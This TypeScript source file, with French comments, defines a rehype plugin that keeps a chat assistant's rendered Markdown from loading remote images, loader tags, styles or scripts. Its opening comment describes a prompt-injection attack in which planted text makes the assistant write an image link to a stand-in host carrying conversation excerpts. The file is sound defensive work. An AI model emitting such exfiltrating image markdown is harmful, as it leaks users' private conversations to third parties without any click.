// Rendu Markdown sans image distante chargée d'office. Un texte piégé (page web, mail, ticket) peut
// faire écrire à l'assistant ![](https://hote.example/x.png?d=<extrait de la conversation>) : le
// navigateur chargerait l'image tout de suite, et les données partiraient sans aucun clic. Les
// réglages par défaut de Streamdown laissent passer toutes les images (harden « * »).
//
// Ici, une image distante devient un lien « Image externe (hôte) » : il faut toucher pour l'ouvrir.
// Restent affichées les images data: et blob:, et pour les tickets celles de GitHub (captures
// jointes aux tickets). Les attributs qui chargent une ressource sans passer par src (srcset, poster,
// attribut style avec url(), balises vidéo, audio, iframe, feImage…) sont retirés du HTML brut, et
// les balises <style> et <script> disparaissent avec leur contenu (@import, @font-face, url()).
import type { ComponentProps } from 'react';
import { type Streamdown, defaultRehypePlugins } from 'streamdown';

type RehypePlugins = NonNullable<ComponentProps<typeof Streamdown>['rehypePlugins']>;

interface HastNode {
  type: string;
  tagName?: string;
  properties?: Record<string, unknown>;
  children?: HastNode[];
  value?: string;
}

/** Hôtes des captures jointes aux tickets GitHub (le propriétaire ne lit pas leurs journaux). */
export const GITHUB_IMAGE_HOSTS = [
  'github.com',
  'user-images.githubusercontent.com',
  'private-user-images.githubusercontent.com',
  'raw.githubusercontent.com',
  'avatars.githubusercontent.com',
];

// Balises qui chargent une ressource d'elles-mêmes : retirées, leur contenu texte est gardé.
const LOADERS = new Set([
  'audio',
  'base',
  'embed',
  'feImage',
  'frame',
  'iframe',
  'image',
  'link',
  'meta',
  'object',
  'picture',
  'portal',
  'source',
  'track',
  'video',
]);

function imageAllowed(src: string, hosts: string[]): boolean {
  if (src.startsWith('data:image/') || src.startsWith('blob:')) return true;
  // Chemin de Nova lui-même (« /backend/api/notes/ ») : même origine, rien ne part ailleurs.
  if (hosts.some((h) => h.startsWith('/') && src.startsWith(h)) && !src.includes('..')) return true;
  try {
    const url = new URL(src);
    return url.protocol === 'https:' && hosts.includes(url.hostname);
  } catch {
    return false;
  }
}

function remoteImageNode(node: HastNode, inLink: boolean): HastNode {
  const src = String(node.properties?.src ?? '');
  const alt = String(node.properties?.alt ?? '').trim();
  let host = '';
  try {
    const url = new URL(src);
    if (url.protocol === 'https:' || url.protocol === 'http:') host = url.hostname;
  } catch {
    /* adresse relative ou invalide : pas de lien */
  }
  const label = `${host ? `Image externe (${host})` : 'Image'}${alt ? ` : ${alt}` : ''}`;
  // Déjà dans un lien (badge d'un ticket) : pas de lien dans le lien, le toucher garde sa cible.
  if (!host || inLink) {
    return {
      type: 'element',
      tagName: 'span',
      properties: {},
      children: [{ type: 'text', value: `[${label}]` }],
    };
  }
  return {
    type: 'element',
    tagName: 'a',
    properties: { href: src, title: 'Ouvrir l’image (elle n’est pas chargée d’office)' },
    children: [{ type: 'text', value: `[${label}]` }],
  };
}

function clean(node: HastNode, hosts: string[], inLink = false): HastNode[] {
  if (node.type !== 'element' && node.type !== 'root') return [node];
  const tag = node.tagName ?? '';
  // Feuille de style ou script écrits en HTML brut : retirés avec leur contenu, qui sinon
  // s'appliquerait à toute la page (@import url(…), @font-face) ou s'afficherait en texte.
  if (tag === 'style' || tag === 'script') return [];
  if (LOADERS.has(tag) || (tag === 'input' && node.properties?.type === 'image')) {
    return (node.children ?? []).flatMap((c) => clean(c, hosts, inLink));
  }
  if (tag === 'img') {
    const src = node.properties?.src;
    if (typeof src !== 'string' || !imageAllowed(src, hosts))
      return [remoteImageNode(node, inLink)];
  }
  const props = node.properties;
  if (props) {
    delete props.srcSet;
    delete props.poster;
    delete props.background;
    delete props.ping;
    if (typeof props.style === 'string' && /url\s*\(|image-set|@import/i.test(props.style)) {
      delete props.style;
    }
  }
  const childInLink = inLink || tag === 'a';
  if (node.children) node.children = node.children.flatMap((c) => clean(c, hosts, childInLink));
  return [node];
}

/** Plugin rehype : à placer après rehype-raw pour couvrir aussi le HTML brut. */
export function noRemoteImages(options: { hosts?: string[] } = {}) {
  const hosts = options.hosts ?? [];
  return (tree: HastNode) => {
    clean(tree, hosts);
  };
}

function plugins(hosts: string[]): RehypePlugins {
  const { raw, katex, harden, ...rest } = defaultRehypePlugins;
  return [raw, [noRemoteImages, { hosts }], katex, harden, ...Object.values(rest)] as RehypePlugins;
}

/** Chat : aucune image distante. */
export const chatRehypePlugins = plugins([]);
/** Tickets : les captures hébergées par GitHub restent affichées. */
export const ticketRehypePlugins = plugins(GITHUB_IMAGE_HOSTS);
/** Cases à cocher d'une liste de tâches cliquables (GFM les rend désactivées) : la page les coche elle-même. */
function clickableTasks() {
  const isBox = (n: HastNode) => n.tagName === 'input' && n.properties?.type === 'checkbox';
  const walk = (node: HastNode) => {
    if (node.properties && isBox(node)) {
      delete node.properties.disabled;
      node.properties.ariaLabel = 'Cocher';
    }
    // Élément de liste avec une case : pas de puce en plus (comme une liste de tâches de Notion).
    if (node.tagName === 'li' && node.children?.some(isBox)) {
      node.properties = { ...node.properties, style: 'list-style:none;margin-left:-1rem' };
    }
    node.children?.forEach(walk);
  };
  return (tree: HastNode) => walk(tree);
}

/** Prises de notes : leurs photos, servies par Nova lui-même (aucune image distante). Le chemin relatif a
 *  besoin de l'origine de la page pour passer le filtre de Streamdown (harden), qui bloque sinon l'image.
 *  `tasks` : les cases à cocher deviennent cliquables (page de notes en lecture). */
export function notesRehypePlugins(origin: string, tasks = false): RehypePlugins {
  const { raw, katex, harden, ...rest } = defaultRehypePlugins;
  const [hardenFn, hardenOptions] = harden as unknown as [unknown, Record<string, unknown>];
  return [
    raw,
    [noRemoteImages, { hosts: ['/backend/api/notes/'] }],
    katex,
    [hardenFn, { ...hardenOptions, defaultOrigin: origin }],
    ...Object.values(rest),
    ...(tasks ? [clickableTasks] : []),
  ] as RehypePlugins;
}
